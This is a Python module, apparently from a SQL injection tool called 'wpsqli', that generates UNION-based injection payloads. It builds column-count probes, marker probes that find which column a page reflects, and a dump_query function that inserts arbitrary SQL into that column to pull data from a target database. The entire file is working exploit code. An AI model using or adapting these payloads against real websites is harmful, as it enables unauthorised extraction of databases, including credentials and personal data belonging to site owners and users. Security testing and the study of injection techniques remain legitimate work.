"""UNION-based payloads. Used when the response reflects query results."""
from wpsqli.payloads.base import BasePayloadFactory, Payload, PayloadSet


class UnionPayloads(BasePayloadFactory):
    technique = "union"

    def build(self, columns_min=1, columns_max=15, marker="wpsqli_marker", **_):
        ps = PayloadSet(technique="union")
        for n in range(columns_min, columns_max + 1):
            cols = ",".join(["NULL"] * n)
            ps.items.append(Payload(
                raw=f"' UNION SELECT {cols}-- -",
                technique="union",
                description=f"Column count probe: {n}",
            ))
            # marker probe — find which column is reflected
            for idx in range(n):
                payload_cols = ",".join(
                    [f"'{marker}{i}'" if i == idx else "NULL" for i in range(n)]
                )
                ps.items.append(Payload(
                    raw=f"' UNION SELECT {payload_cols}-- -",
                    technique="union",
                    description=f"Reflection probe col {idx} of {n}",
                    expected_marker=f"{marker}{idx}",
                ))
        return ps

    def dump_query(self, columns: int, reflect_col: int, sql: str, marker="wpsqli"):
        """Build a UNION payload that places `sql` into the reflected column."""
        parts = []
        for i in range(columns):
            if i == reflect_col:
                parts.append(f"({sql})")
            else:
                parts.append("NULL")
        return f"' UNION SELECT {','.join(parts)}-- -"
